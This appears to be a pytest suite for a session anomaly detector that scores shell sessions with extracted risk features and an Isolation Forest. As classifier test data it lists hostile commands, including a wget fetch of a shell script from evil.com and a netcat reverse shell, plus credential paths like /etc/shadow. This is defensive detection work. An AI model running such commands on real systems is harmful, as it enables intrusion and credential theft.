"""
Tests for feature extraction and Isolation Forest anomaly detection.

ML testing philosophy:
- Validate output STRUCTURE and TYPES (not exact score values)
- Validate RELATIVE ORDERING (anomalous scores lower than normal)
- Validate HIGH-CONFIDENCE cases (extreme outliers always rank below normal median)
- Validate DETERMINISM (seeded model produces identical output on identical input)
"""

import pytest
import numpy as np

from src.pipeline.feature_extractor import (
    extract_features,
    SessionFeatures,
    _is_high_risk_command,
    _is_sensitive_file,
)
from src.pipeline.anomaly_detector import SessionAnomalyDetector, AnomalyDetectionResult


# ===========================================================================
# Feature Extraction
# ===========================================================================

@pytest.mark.pipeline
class TestFeatureExtraction:

    def test_feature_vector_shape_and_validity(self, minimal_session):
        features = extract_features(minimal_session)
        arr = features.to_array()
        assert isinstance(features, SessionFeatures)
        assert len(arr) == len(SessionFeatures.feature_names()) == 10
        assert np.all(np.isfinite(arr)), "Feature array contains NaN or inf"

    def test_normal_commands_produce_zero_risk(self):
        session = {"session_id": "t", "commands": ["ls /var/log", "df -h", "uptime"],
                   "files_accessed": [], "duration_seconds": 180,
                   "bytes_transferred": 1024, "privilege_escalations": 0, "failed_auth_attempts": 0}
        f = extract_features(session)
        assert f.high_risk_command_count == 0
        assert f.sensitive_file_count == 0

    def test_attack_session_produces_nonzero_risk(self, high_risk_session):
        f = extract_features(high_risk_session)
        assert f.high_risk_command_count > 0
        assert f.sensitive_file_count > 0
        assert f.high_risk_command_ratio > 0.0

    def test_bytes_per_second_and_zero_duration_safe(self):
        s1 = {"session_id": "bps", "commands": [], "files_accessed": [],
               "duration_seconds": 100, "bytes_transferred": 1000,
               "privilege_escalations": 0, "failed_auth_attempts": 0}
        assert extract_features(s1).bytes_per_second == pytest.approx(10.0)

        s2 = {**s1, "duration_seconds": 0}  # must not raise ZeroDivisionError
        assert np.isfinite(extract_features(s2).bytes_per_second)

    def test_unique_command_deduplication(self):
        session = {"session_id": "dup", "commands": ["ls /tmp", "ls /var", "ls /etc"],
                   "files_accessed": [], "duration_seconds": 60, "bytes_transferred": 0,
                   "privilege_escalations": 0, "failed_auth_attempts": 0}
        f = extract_features(session)
        assert f.unique_command_count == 1
        assert f.command_count == 3

    @pytest.mark.parametrize("cmd,expected", [
        ("wget http://evil.com/shell.sh", True),
        ("nc -e /bin/bash 1.2.3.4 4444", True),
        ("nmap -sS 10.0.0.0/8", True),
        ("crontab -e", True),
        ("ls /var/log", False),
        ("docker ps", False),
        ("git pull origin main", False),
    ])
    def test_high_risk_command_classification(self, cmd, expected):
        assert _is_high_risk_command(cmd) == expected

    @pytest.mark.parametrize("path,expected", [
        ("/etc/shadow", True),
        ("/.ssh/authorized_keys", True),
        ("/root/.bashrc", True),
        ("/home/user/report.txt", False),
        ("/var/log/app.log", False),
    ])
    def test_sensitive_file_classification(self, path, expected):
        assert _is_sensitive_file(path) == expected


# ===========================================================================
# Anomaly Detector — lifecycle
# ===========================================================================

@pytest.mark.pipeline
class TestAnomalyDetectorLifecycle:

    def test_predict_before_fit_raises(self, all_sessions):
        with pytest.raises(RuntimeError, match="fit"):
            SessionAnomalyDetector().predict(all_sessions)

    def test_invalid_contamination_raises(self):
        with pytest.raises(ValueError, match="contamination"):
            SessionAnomalyDetector(contamination=0.0)

    def test_fit_sets_state(self, all_sessions):
        d = SessionAnomalyDetector()
        assert not d.is_fitted
        d.fit(all_sessions)
        assert d.is_fitted
        assert d.training_size == len(all_sessions)


# ===========================================================================
# Anomaly Detector — output schema and behavioral correctness
# ===========================================================================

@pytest.mark.pipeline
class TestAnomalyDetectionOutput:

    def test_result_schema(self, fitted_detector, all_sessions):
        results = fitted_detector.predict(all_sessions)
        assert len(results) == len(all_sessions)
        for r, s in zip(results, all_sessions):
            assert isinstance(r, AnomalyDetectionResult)
            assert r.session_id == s["session_id"]
            assert isinstance(r.is_anomaly, bool)
            assert isinstance(r.anomaly_score, float)
            assert isinstance(r.features, SessionFeatures)

    def test_anomalous_sessions_score_lower_than_normal(
        self, fitted_detector, normal_sessions, anomalous_sessions
    ):
        avg_normal = np.mean([r.anomaly_score for r in fitted_detector.predict(normal_sessions)])
        avg_anom = np.mean([r.anomaly_score for r in fitted_detector.predict(anomalous_sessions)])
        assert avg_anom < avg_normal

    def test_extreme_outlier_below_normal_median(self, fitted_detector, normal_sessions, high_risk_session):
        median_normal = np.median([r.anomaly_score for r in fitted_detector.predict(normal_sessions)])
        [result] = fitted_detector.predict([high_risk_session])
        assert result.anomaly_score < median_normal

    def test_prediction_is_deterministic(self, fitted_detector, all_sessions):
        a = fitted_detector.predict(all_sessions)
        b = fitted_detector.predict(all_sessions)
        assert all(x.anomaly_score == pytest.approx(y.anomaly_score) for x, y in zip(a, b))

    def test_some_but_not_all_sessions_flagged(self, fitted_detector, all_sessions):
        flagged = [r for r in fitted_detector.predict(all_sessions) if r.is_anomaly]
        assert 0 < len(flagged) < len(all_sessions)

    def test_summarizer_gating_and_output(self, fitted_detector, all_sessions):
        calls = []

        def mock_summarizer(session, features):
            calls.append(session["session_id"])
            return f"Risk detected in {session['session_id']}"

        results = fitted_detector.predict(all_sessions, summarizer=mock_summarizer)
        flagged_ids = {r.session_id for r in results if r.is_anomaly}

        assert set(calls) == flagged_ids
        assert all(r.summary is not None for r in results if r.is_anomaly)
        assert all(r.summary is None for r in results if not r.is_anomaly)
